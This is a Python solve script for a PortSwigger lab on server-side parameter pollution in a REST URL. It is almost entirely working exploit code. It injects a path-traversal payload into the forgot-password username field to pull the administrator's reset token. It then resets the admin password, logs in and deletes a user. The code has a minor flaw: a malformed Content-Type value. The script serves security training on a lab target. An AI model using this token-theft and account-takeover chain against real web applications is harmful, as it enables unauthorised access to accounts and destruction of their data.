#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Exploiting server-side parameter pollution in a REST URL.

The forgot-password username parameter is embedded in a server-side REST URL path.
Path traversal reaches the internal field endpoint to retrieve the admin's reset token.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def get_csrf(session: requests.Session, lab_host: str) -> str:
    resp = session.get(f"https://{lab_host}/forgot-password", verify=False)
    match = re.search(r'name="csrf" value="([^"]+)"', resp.text)
    return match.group(1) if match else ""


def get_reset_token(session: requests.Session, lab_host: str, csrf: str) -> str:
    payload = "../../v1/users/administrator/field/passwordResetToken#"
    resp = session.post(
        f"https://{lab_host}/forgot-password",
        data={"csrf": csrf, "username": payload},
        headers={"Content-Type": "x-www-form-urlencoded"},
        verify=False,
    )
    match = re.search(r'"result"\s*:\s*"([a-z0-9]+)"', resp.text)
    return match.group(1) if match else None


def reset_password(session: requests.Session, lab_host: str, token: str, new_password: str) -> str:
    resp = session.get(
        f"https://{lab_host}/forgot-password",
        params={"passwordResetToken": token},
        verify=False,
    )
    csrf_match = re.search(r'name="csrf" value="([^"]+)"', resp.text)
    if not csrf_match:
        return "Could not find CSRF token on reset page."
    csrf = csrf_match.group(1)

    resp = session.post(
        f"https://{lab_host}/forgot-password",
        data={"csrf": csrf, "passwordResetToken": token, "new-password-1": new_password, "new-password-2": new_password},
        headers={"Content-Type": "x-www-form-urlencoded"},
        verify=False,
    )
    return "Password reset." if resp.status_code in (200, 302) else f"Reset failed: {resp.status_code}"


def delete_carlos(session: requests.Session, lab_host: str, password: str) -> None:
    csrf_resp = session.get(f"https://{lab_host}/login", verify=False)
    csrf_match = re.search(r'name="csrf" value="([^"]+)"', csrf_resp.text)
    csrf = csrf_match.group(1) if csrf_match else ""

    session.post(
        f"https://{lab_host}/login",
        data={"csrf": csrf, "username": "administrator", "password": password},
        headers={"Content-Type": "x-www-form-urlencoded"},
        verify=False,
    )
    resp = session.get(f"https://{lab_host}/admin/delete?username=carlos", verify=False)
    print("[+] Carlos deleted." if resp.status_code in (200, 302) else f"[-] {resp.status_code}: {resp.text[:200]}")


def main():
    parser = argparse.ArgumentParser(
        description="SSPP in REST URL — traverse to admin reset token and delete carlos"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    parser.add_argument("--new-password", default="pwned123", help="Password to set for administrator")
    args = parser.parse_args()

    session = requests.Session()

    print("[*] Getting CSRF token...")
    csrf = get_csrf(session, args.lab_host)

    print("[*] Fetching administrator's reset token via path traversal...")
    token = get_reset_token(session, args.lab_host, csrf)
    if not token:
        print("[-] Could not retrieve reset token.")
        return
    print(f"[+] Reset token: {token}")

    print(f"[*] Resetting administrator password to '{args.new_password}'...")
    print(reset_password(session, args.lab_host, token, args.new_password))

    print("[*] Logging in and deleting carlos...")
    delete_carlos(session, args.lab_host, args.new_password)


if __name__ == "__main__":
    main()
